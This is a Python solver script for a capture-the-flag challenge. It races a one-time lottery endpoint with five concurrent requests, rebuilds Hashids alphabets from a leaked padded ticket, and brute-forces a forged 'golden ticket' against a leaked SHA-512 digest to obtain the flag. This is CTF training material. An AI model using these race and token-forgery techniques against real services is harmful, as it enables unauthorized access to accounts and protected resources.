#!/usr/bin/env python3
"""
The Lottery Race -- solver.

Two bugs combined:
  1. /lottery has a check-then-sleep race: up to MAX_RACE=5 concurrent
     requests all pass the `lottery_done` check before sleeping, so we obtain
     several one-time tickets for known wallet values.
  2. The "golden ticket" for wallet 31337 is a Hashids encoding (min length
     110) used as an auth token. Its oversized padding leaks the shuffled
     alphabets, and /flag leaks sha512(golden_ticket) as an oracle.

Because 1337 % 100 == 31337 % 100 == 37, both wallets share the same lottery
character and number alphabet. 31337 is 3 base-44 digits, so brute-forcing the
alphabet positions is only 44*43*42 = 79,464 guesses, verified by the sha512.
"""
import concurrent.futures
import hashlib
import itertools
import re

import requests

BASE_URL = "http://REDACTED"  # challenge URL
START_WALLET = 1337
TARGET_WALLET = 31337
MIN_LENGTH = 110


def reorder(string, salt):
    """Hashids' deterministic alphabet shuffle."""
    string = list(string)
    index = 0
    integer_sum = 0
    for i in range(len(string) - 1, 0, -1):
        integer = ord(salt[index])
        integer_sum += integer
        j = (integer + index + integer_sum) % i
        string[i], string[j] = string[j], string[i]
        index = (index + 1) % len(salt)
    return "".join(string)


def login():
    session = requests.Session()
    response = session.get(BASE_URL + "/login", timeout=10)
    response.raise_for_status()
    return session.cookies["session"], session.cookies["ticket"]


def race(session_id):
    """Send the maximum five lottery requests at the same time."""
    def play(_):
        response = requests.get(
            BASE_URL + "/lottery",
            cookies={"session": session_id},
            timeout=10,
        )
        data = response.json()
        return data.get("wallet"), response.cookies.get("ticket")

    with concurrent.futures.ThreadPoolExecutor(max_workers=5) as pool:
        return [x for x in pool.map(play, range(5)) if all(x)]


def add_guard_information(known_guards, wallet, ticket):
    # These tickets have a five-character inner token.
    first_guard, lottery, first_digit, _, second_guard = ticket[53:58]
    values_hash = wallet % 100
    i1 = (values_hash + ord(lottery)) % 4
    i2 = (values_hash + ord(first_digit)) % 4
    known_guards[i1] = first_guard
    known_guards[i2] = second_guard


# Get the stable ticket for wallet 1337.
sid, start_ticket = login()

# Learn the ordered guard alphabet from known wallet/ticket pairs.
known_guards = {}
add_guard_information(known_guards, START_WALLET, start_ticket)

for _ in range(20):
    for wallet, ticket in race(sid):
        add_guard_information(known_guards, wallet, ticket)
    if len(known_guards) == 4:
        break
    # The account has now used its lottery, so create another one.
    sid, _ = login()

assert len(known_guards) == 4
guards = "".join(known_guards[i] for i in range(4))
print(f"[+] Guards: {guards}")

# Extract two complete padding alphabets from the long 1337 ticket.
p1 = start_ticket[58:80] + start_ticket[31:53]
p2 = start_ticket[80:102] + start_ticket[9:31]
p3 = reorder(p2, p2)
print(f"[+] P1: {p1}")
print(f"[+] P2: {p2}")

# Ask the server for the digest of the correct golden ticket.
error = requests.get(BASE_URL + "/flag", timeout=10).json()["error"]
golden_hash = re.search(r"[0-9a-f]{128}", error).group(0)
print(f"[+] Golden SHA-512: {golden_hash}")

# Both wallets have values_hash 37, so they share lottery char and alphabet.
lottery = start_ticket[54]
values_hash = TARGET_WALLET % 100

golden_ticket = None
# 31337 is three base-44 digits: guess the alphabet chars at positions 16,8,9.
for digit1, digit2, digit3 in itertools.permutations(p1, 3):
    encoded = lottery + digit1 + digit2 + digit3
    # Add the two guards exactly as Hashids does.
    encoded = guards[(values_hash + ord(encoded[0])) % 4] + encoded
    encoded += guards[(values_hash + ord(encoded[2])) % 4]
    # Add the already-leaked padding layers.
    for alphabet in (p1, p2, p3):
        split_at = len(alphabet) // 2
        encoded = alphabet[split_at:] + encoded + alphabet[:split_at]
        if len(encoded) > MIN_LENGTH:
            excess = len(encoded) - MIN_LENGTH
            start = excess // 2
            encoded = encoded[start:start + MIN_LENGTH]
    if hashlib.sha512(encoded.encode()).hexdigest() == golden_hash:
        golden_ticket = encoded
        break

assert golden_ticket is not None
print(f"[+] Golden ticket: {golden_ticket}")

result = requests.get(
    BASE_URL + "/flag",
    cookies={"ticket": golden_ticket},
    timeout=10,
)
print(result.text)  # {"flag": "ASIS{h4shId5_!5_n0T_5aF3!!!!!}", "ok": true}
